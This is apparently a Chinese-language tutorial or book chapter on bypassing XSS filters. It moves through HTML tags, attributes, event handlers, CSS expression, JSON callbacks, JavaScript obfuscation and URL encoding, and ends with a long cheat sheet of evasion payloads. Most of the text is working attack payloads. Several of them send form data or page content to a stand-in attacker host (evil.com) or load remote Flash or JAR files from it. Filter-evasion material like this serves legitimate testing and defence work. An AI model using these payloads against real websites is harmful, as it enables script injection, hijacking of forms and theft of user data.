由于现代浏览器对 XHTML 的支持，使得我们可以在某些浏览器的某些版本中插入 XML 代码、SVG代码或未知标签。如在 IE 6下可以构造如下代码：

```html
<XSS STYLE="xss:expression(alert('XSS'))">
```

我们可以通过 fuzzing 的方式确认究竟哪些标签可用，哪些标签不可用。通常情况下，黑名单的过滤器总会留下漏网之鱼。例如：

```html
<isindex PROMPT='click picture' action="javascript:alert(1)" src="http://www.baidu.com/img/logo.png" style="width:290;height:171" type="image">
<BGSOUND SRC="javascript:alert('XSS');">
<META HTTP-EQUIV='refresh' CONTENT="0;url=javascript:alert('XSS');">
```

有些过滤器的 HTML Parser 很强大，会判断当前代码段是否存在于注释中，如果是注释，则忽略，这样做的目的是为了维持用户数据的最大完整性，但是却给了我们可乘之机。如有些过滤器的判断注释的方法为：`<!--.*-->` ，但注释可以这样写：`bbb<!-- aaa <!-- aaa-->ccc -->bbb` ，这样 “ccc” 代码就暴露出来可以执行了。

而与之相反，有些HTML Parser不关心是否有注释，只关心 HTML标签、属性、属性值是否有问题，如标签是否是`<script>` ，属性是否是 JavaScript 事件，属性值是否是伪协议等，但是由于注释优先级较高，我们可以构造以下一段代码：

```html
<!--<a href="--><img src=x onerror=alert(1)//">test</a>
```

扫描器忽略了 HTML 注释后，会认为下面这段是一个完整的 HTML语句

```html
<a href="--><img src=x onerror=alert(1)//">test</a>
```

还有一种特殊的注释：IE HTML条件控制语句

```html
<!--[if IE]>所有的IE可识别<![endif]-->
<!--[if IE 6]>仅IE6可识别<![endif]-->
<!--[if lt IE 6]>IE6 以及 IE6 以下版本可识别<![endif]-->
<!--[if gte IE 6]>IE6 以及 IE6 以上版本可识别<![endif]-->
```

这是IE独有的，执行方式如下：

```html
<!--[if]><script>alert(1)</script -->
<!--[if]><img src=x onerror=alert(1)//]> -->
```

在 HTML 语法中有标签优先级的概念，有些标签如`<textarea>、<title>、<style>、<script>、<xmp>` 等具有非常高的优先级，使得其结束标签可以直接中断其他的标签的属性：

```html
<title><ahref="</title><img src=x onerror=alert(1)//">
<style><ahref="</style><img src=x onerror=alert(1)//">
```

如果过滤器将如上标签也过滤了，那么我们也可以尝试一下这些方式：

```html
<? foo="><script>alert(1)</script>">
<! foo="><script>alert(1)</script>">
</ foo="><script>alert(1)</script>">
<% foo="%><script>alert(1)</script>">
```

前三种可在 Firefox 和 Webkit 浏览器中执行，第四种可以在 IE 中执行。如果过滤器是基于黑名单过滤的，那么有可能会忽略这些。

#### 2.属性

HTML标签中的属性同样也是大小写不敏感的，并且属性值可以用双引号引起来，也可以用单引号，甚至不用引号在HTML语法上也是正确的。而且在 IE 下面还可以用反引号来包括属性值，形式分别如下：

```html
<img src="#">
<img SRC='#'>
<img sRC=#>
<img src=`#`>
```

此外，标签和属性之间、属性名和等号之间、等号和属性值之间可以用空格、换行符（chr(13)）、回车符（chr(10)）、或者 tab （chr(9)）等，并且个数不受限制。

这样的混淆方法是可以在各大浏览器上执行的。另外，我们还可以在属性值的头部和尾部（引号里面）插入系统控制字符，即 ASCII 值为 1~32 这32 个控制字符，不同的浏览器都有各自的处理方式，如下：

```html
<a &#8 href="&#32javascript:alert(1)">test</a>
```

是可以在 IE、Firefox、Chrome 下执行的，但语句：

```html
<a &#8 href="&#32javascript:alert(1)&#27">test</a>
```

就仅可以在 IE 和 Firefox 下执行。

HTML属性按用途分，大致可以分普通属性、事件属性、资源属性几种。

对于**普通属性**，如果我们可以控制的变量是属性值，那么我们能做的就只能是突破当前属性，尝试去构造新属性或者新标签。但如果属性值是被引号包括的，对方也过滤了引号，或者做了 HTMLEncode转义，那么既没有XSS 安全隐患，也没有可以利用的方式。

不过目前这里至少有两个特例：

```html
<img src="x` ` <script>alert(1)</script>"` `>   (IE 6)
<img src= alt=" onerror=alert(1)//"> (IE、Firefox、Chrome、Opera等)
```

如果我们所能控制的是**事件属性**，除了突破属性之外，最直接的手段就是直接插入我们的代码。

例子：

```php+html
<a href="#" onclick="do_some_func(\'<?=$_GET['a']?>\')">test</a>
```

针对这个例子构造参数，结果为：

```html
<a href="#" onclick="do_some_func('x');alert(1);//')">test</a>
<a href="#" onclick="do_some_func('',alert(1),'')">test</a>
```

第一段代码将之前的函数闭合，然后构造自己的新代码。第二段代码利用了一个函数可以在另一个函数中执行的特性，也就是JavaScript中的匿名函数。

还有一个常识，HTML中通过属性定义的事件在执行时会做 HTMLDecode编码，这意味着我们的代码被转义为如下形式，依旧可以执行。

```html
<a href="#" onclick="do_some_func('&#039;,alert(1),&#039;)">test</a>
```

对于**资源类属性**，我们可以理解为属性值需要为 URL 的属性，通常，属性名都为 src 或 href 。这类属性一般都支持浏览器的预定义协议，包括 http: ftp: file: https: javascript: vbscript: mailto: data: 等。

有一些是网络交互协议，有一些是本地协议，我们称本地协议为伪协议，由于其可以调用本地程序执行命令这一点，使得它成为我们在 XSS 中利用的对象。

常见的支持资源属性的 HTML 标签举例：

```html
APPLET,EMBED,FRAME,IFRAME,IMG,
INPUT type=image,
XML,A,LINK,AREA,
TABLE\TR\TD\TH 的 BACKGROUND 属性,
BGSOUND,AUDIO,VIDEO,OBJECT,META refresh,SCRIPT,BASE,SOURCE
```

同 HTML 标签和属性的特点相似，伪协议的协议名也是不区分大小写的，并且跟事件相仿，数据也可以做自动的 HTMLDecode 解码以及进制解码，所以我们可以有多种利用方法：

```html
<iframe src="jAVasCriPt:alert('xss')">
<iframe src="javascript:&#x61;&#x6c;&#x65;&#x72;&#x74;(&quot;&#88&#83&#83&quot;)">
<iframe src="javascript:alert(String.fromCharCode(88,83,83))">
```

另外有几个不常用的属性也支持伪协议：

```html
<img dynsrc="javascript:alert('xss')"> (IE6)
<img lowsrc="javascript:alert('xss')"> (IE6)
<isindex action=javascript:alert(1) type=image>
```

有时在过滤器仅过滤了 src 和 href 中的伪协议时，我们可以用这种属性绕过。还有一些常用标签的不常见属性：

```html
<input type="image" src="javascript:alert('xss');">
```

#### 3.HTML事件

另一种特殊的 HTML 属性是事件属性，一般以 on 开头，它继承了普通 HTML 属性的所有特点：大小写不敏感，引号不敏感等。

如果我们想知道对方的过滤器过滤了哪些事件属性，最简单的方式是用 fuzzing机制，使用

```html
<div on****="aaa">a</div>
```

这种形式将所有的事件都生成出来，然后试探目标站点都过滤了哪些。

也可以使用 onabcd 这样的假事件属性构造语句，如果过滤了，说明对方的过滤器可能使用了白名单，或者是把所有以 on 开头的属性全部过滤掉了。

### CSS 中的代码注入技巧

以一段 CSS为例

```css
@charset "UTF-8";
body{
    background:red;
    font-size:16px;
}
a{
    font-size:14px!important;
}
```

其中，body 和 a 为选择符；background、font-size为属性名，后面为属性值；@charset为规则；!important为声明。其中能被我们利用插入XSS脚本的地方只有 CSS 资源类属性值和 @import 规则，以及一个只能在 IE 浏览器下执行的属性值 expression。

另外，@charset这个规则虽然不能被利用插入XSS 代码，但是在某种情况下会对我们绕过过滤器给予很大的帮助。

与 HTML 类似，CSS 的语法同样对大小写不敏感，属性值对单双引号不敏感，对资源类属性来说，URL部分的单双引号以及没有引号也都不敏感，并且凡是可以使用空格的地方使用 tab 制表符、回车和换行也都可以被浏览器解析。

#### 1.CSS 资源类属性

CSS 的一些资源类属性的 XSS 利用也是通过 伪协议来完成的，这种方式目前只能在 IE 下被执行，并且 IE 9 已经可以防御住，这类属性基本上都是设置背景图片的属性，如 background、background-image、list-style-image 等。关键字主要有 2 个，javascript、vbscript，其用法大致如下：

```css
body{background-image:url('javascript:alert(1)');}
BODY{BACKGROUND-image:url(JavaSCRiPt:alert(1));}
BODY{BACKGROUND-image:url(vbscript:msgbox(2));}
li {list-style-image: url("javascript:alert('XSS')");}
```

CSS还有一类资源类属性可以嵌入 XML、CSS或者 JavaScript如 IE 独有的 behavior 以及规则@import。

behavior 引入的是一段含 JavaScript 的代码片段。需要注意的是，引用的文件不能够跨域，且路径是相对于 CSS 文件的路径或者是绝对路径，格式如下：

```css
<PUBLIC:COMPONENT lightWeight='true'>
<PUBLIC:ATTACH EVENT="ondocumentready" FOR="element" ONEVENT="main()" />
<script type="text/javascript">
function main(){
    alert("XSS");
}
</script>
</PUBLIC:COMPONENT>
```

而规则@import 引入的是一段 CSS 代码，利用方式与正常的 CSS 利用相同。

由于在 CSS 属性名的任何地方都可以插入反斜线 “\” 以及反斜线 +0 的各种组合，如：

```css
@\imp\ort "url";
@Imp\0000orT "url";
@\i\0\M\00p\000o\0000\00000R\000000t "url"
```

#### 2.expression

expression是 IE 所独有的 CSS 属性，其目的就是为了插入一段 JavaScript 代码，示例如下：

```css
a{text:expression(target="_blank");}
```

当在 IE 下执行这段 CSS 后，它会给所有的链接都加上 target=“_blank” 属性。如果替换 alert(1) ,那么刷新页面后就会不断地弹出窗口。

expression中的代码相当于一段 JavaScript 匿名函数在当前页面的生命周期内是不断循环执行的。

如何打断？使用下面的代码：

```css
expression(if(window.x!=1){alert(1);window.x=1;});
```

我们可以使用注释来进行混淆

```css
body{xss:e/**/xpression((window.x==1)?'':eval('x=1;alert(2);'));}
body{/*a*/x/*a*/ss/*a*/:/*a*/e/**/xpression/*a*/((window.x==1)?'':eval('x=1;alert(2);'));}
```

而且在 IE 6 下甚至可以用全角字符来混淆 expression关键字，也可以执行，达到绕过过滤器的目的。

同样可以使用 UTF-7 编码达到绕过过滤器的目的。

### JavaScript 中的代码注入技巧

当 XSS 点出现在 JavaScript 代码的变量中时，只要我们可以顺利闭合之前的变量，接下来就可以插入我们的代码了。

如果对方的站点使用了 addslashes，这样单引号、双引号和反斜线前面都会增加一条反斜线，这种情况可以采用宽字节的方式吃掉反斜线。

或者也可以使用下面的语句：

```html
var a = "123</script><script>alert(1);</script>";
```

对 HTML 页面中的 JavaScript 代码来说，`</script>`闭合标签具有最高优先级，可以在任何位置中断 JavaScript 代码。

#### 1.JSON

根据需求的不同，JSON大体上有两种格式：没有 callback 函数名的 裸Object 形式，和有 callback 函数名的参数调用 Object 的形式，格式如下：

```json
[{"a":"b"}]
callback([{"a":"b"}])
```

后者的存在主要是为了跨域数据传输的需要。

一些应用为了维持数据接口的定制性，通常会让数据请求方在请求参数中提供 callback 函数名，而不是由数据提供方定制，如请求方发起请求：

```http
get_json.php?id=123&call_back=some_function
```

数据提供方提供数据的 callback 格式为：

```json
some_function([{'id':123,data:'some_data'}]);
```

在这个过程中，如果数据提供方没有对 callback 函数名做安全过滤，并且页面本身也没有对 HTTP 响应头中的 Content-Type 做限制，那么我们便跨域直接对 callback 参数进行利用：

```http
get_json.php?id=123&call_back=<script>alert(1)</script>
```

那么数据提供方返回的数据就会成为如下形式：

```json
<script>alert(1)</script>([{'id':123,data:'some_data'}]);
```

由于页面是可访问的，浏览器默认就会当成 HTML 来解析，使得我们的 XSS 得以执行。

而且由于callback函数处于文件开头，我们可以使用 “`+/v8`” 等字符让 IE 浏览器认为这是一个 UTF-7 编码的文件，之后再将我们的 XSS 代码进行 UTF-7 编码放进来即可。（这种方式已经成为历史）payload如下：

```http
get_json.php?id=123&callback=%2B%2Fv8%20%2BADw-script%2BAD4-alert(1)%2BADw-%2Fscript%2BAD4
```

如果数据提供方给 JSON 数据页面 HTTP 响应头设置 Content-Type，可以存在被绕过的情况。

- “text/javascript” 在IE下有效，在 Firefox下我们的代码依旧能够执行。
- “text/plain” 在Firefox下有效，在IE下会执行。
- “application/x-zip-compressed” 对于XSS攻击在IE下会失效。

一般认为设置成“application/json” 相对来说还是比较有效的，不过还是存在突破的可能性。

因为 IE 浏览器确定文件类型时不完全依赖 Content-Type ，有时，如果我们直接增加一个 URL 参数为 a.html ，IE会认为这是一个 HTML 文件而忽略 Content-Type，使用 HTML 来解析文件。

将其放到如下位置，就有可能绕过 Content-Type：

```http
foo.cgi?id=123&a.html
foo/?id=123&a.html
foo.php/a.html?id=123(apache 服务器会忽略掉 /a.html 去请求 foo.php)
```

#### 2.JavaScript中的代码混淆

有时虽然可以插入一个 alert(1) 这样的代码，但是想插入更多时，发现代码被做了 HTMLEncode 过滤，这时我们可以采用之前提到的方法，进行进制转换后使用 eval 来执行：

```javascript
eval(String.fromCharCode(97,108,101,114,116,40,49,41,59));
```

如果对输入的内容有字数限制，我们甚至可以输入 eval(name) 来做执行入口，然后在另一个可控制的页面（如攻击者的网站）放置如下一段代码：

```html
<script>
window.name = "alert('xss')";
location.href = "http://target.com/xss.php";
</script>
```

另一种，过滤器情况可能与之相反，没有限制字数，却过滤了大部分函数，如 eval、alert、http链接之类，那么我们都可以采取一些手段来绕过过滤器，如用 `(0)['constructor']['constructor']`来代替 eval，用 'h'+'t'+'t'+'p'来绕过简单的链接过滤等。

还可以使用类似JSFUCK等方式。

除此之外，我们也可以使用 Flash 来绕过过滤器和隐藏我们的脚本内容：

```html
<embed allowscriptaccess="always" src="http://www.evil.com/x.swf" />
```

### 突破URL过滤

有的时候，我们注入 URL 时，可以参考如下一些技巧来绕过过滤：

```html
正常 <A HREF="http://66.102.7.147/">XSS</A>
URL编码 <A HREF="http://%36%36%2e%31%30%32%2e%37%2e%31%34%37/">XSS</A>
十进制 <A HREF="http://1113982867/">XSS</A>
十六进制 <A HREF="http://0x42.0x0000066.0x7.0x93/">XSS</A>
八进制 <A HREF="http://0102.0146.000700000223/">XSS</A>
混合编码 <A HREF="http://6&#9;6.000146.0x7.147/">XSS</A>
不带http协议 <A HREF="//www.google.com/">XSS</A>
最后加个点 <A HREF="http://www.google.com./">XSS</A>
```

### 更多经典的混淆Check List

```html
简要说明	XSS利用点
非IE实体编码	<a href="javascript&colon;alert&lpar;1&rpar;">click</a>
非IE实体编码（变异）	<a href="javascript&#X0000000000000000003A(alert(1))">click</a>
Opera data协议base64	<a href="data:image/svg+xml;base64,<<<<PHNj cmlwdCB4bWxucz0iaH你R0cDovL3d3d y53My5vcmc妹vMjAwMC9zdmciPmFsZXJ0KDEpPC9zY3Jpc HQ+><>">click</a>
Firefox data协议（空格分隔）	<a href="data:D;base 64,PHNj cmlwdD5hbGV ydC hkb2N1bWVudC5 kb21haW4pP C9zY3JpcHQ+ ">click</a>
Firefox feed协议	<a href="feed&colon;feed&#58javascript:alert(1)">click</a>
IE 6/IE 7	<base href=vbscript&#0000058ABC/><img/src=alert(1)>
标签优先级特性	<xmp><img alt="</xmp><img src=xx:xx onerror=alert(1)//">
非IE注释	<noembed><!--</noembed><svg/onload=alert(1)+l-->
IE条件注释bug	<!--[if<img src=xx:xx onerror=alert(1)//]-->
Chrome	<meta http-equiv="refresh" content="-.00e00,javascript&colon;alert(1)">
Firefox	<meta http-equiv="refresh" content=",data:D,<script>alert(1)</script>">
IE 6/IE 7 URL注入	<meta http-equiv="refresh" content="..... url=http://www.evil.com/?&#59url=javascript:alert(1)">
WebKit code属性	<embed code=\\\//evil.com/xss.swf allowScriptAccess=always>
Firefox jar-uri	<iframe src=jar://evil.com/xss.jar!1.html >
formaction	<isindex formaction=javascript:alert(1) type=image src=[图片地址] >
新属性	<iframe srcdoc="<script>alert(1)</script>"></iframe>
SVG特性	<svg><script/xlink:href=data:;;;base64,YWxlcnQoMSk=></script>
SVG特性	<svg><script>//&#8232&#97&#108&#101&#114&#116&#40&#49&#41</script>
Opera SVG	<svg><image/filter='url("data:image/svg-xml,%3cscript%20xmlns=%22http://www.w3.org/2000/svg%22>alert(1)%3c/script>")'>
Firefox新标签新属性	<math xlink:href="javascript:alert(2)"><maction actiontype="statusline#http://evil.com">click </maction></math>
IE解析bug	<input value="<script>alert(1)</script>" ` />
非IE解析bug	<input value/="><script>alert(1)</script>" />
IE解析bug	<img src=http://evil.com/?xss=`123 alt="`><body/onload=alert(1)//" >
IE	<img src=``onerror=alert(1) >
浏览器bug	<img src= alt=" onerror=alert(1)//" >
IE解析bug	<img src=`<body/onload=alert(1) />
IE data协议（CSS里）	<style>@\[0x0b]\ \ I\mpor\t[0x0b]da[0x0a]ta:,%2A%7b%78%3A%65%78%70%72%65%73%73% 69%6F%6E%28%77%72%69%74%65%28%31%29%29%7D;
IE诡异闭合	<!DOCTYPE html><style>*{background:\\\url(http://evil.com /?;x_:expression(write(1))
IE诡异闭合	<div style="font-family:}0=expression(write(1))">
链接劫持	<base href="//evil.com?"
表单劫持	<input value="123 >>[inj]"formaction=//evil.com <<[inj] ">
表单劫持	<button form="test" formaction="//evil.com">
内容窃取（需要点击）	<form/action=//evil.com><button><textarea/name=/>
IE内容窃取	<img src=`//evil.com?
IE<9 vbscript	<body/onload=\\\vbs\\\::::::::alert+'s'+[000000]+'g'+[000000]+'l'::::::::>
SVG解析异常	<svg><script>a='<svg/onload=alert(1)></svg>';alert(2)</script>
Chrome异常	<body/onload=throw['=alert\x281\x29//',onerror=setTimeout]>
Chrome诡异闭合	<body/onload="$})}}}});alert(1)({0:{0:{0:function(){0({">
Firefox E4X	<script>location=<>javas{[function::[<>status</>]]}cript:alert%281%29</></script>
IE location	script>-{valueOf:location,toString:[].pop,0:'vbscript:alert%281%29',length:1}</script>
Opera按空格执行	<link href="javascript:alert(1)" rel="next">
Firefox	<applet code=javascript:alert(1)>
Firefox	<embed src=javascript:alert(1)>
WebKit	<svg><oooooo/oooooooooo/onload=alert(1)>
```

除了这些，我们可以参考http://html5sec.org/上整理的 CheckList
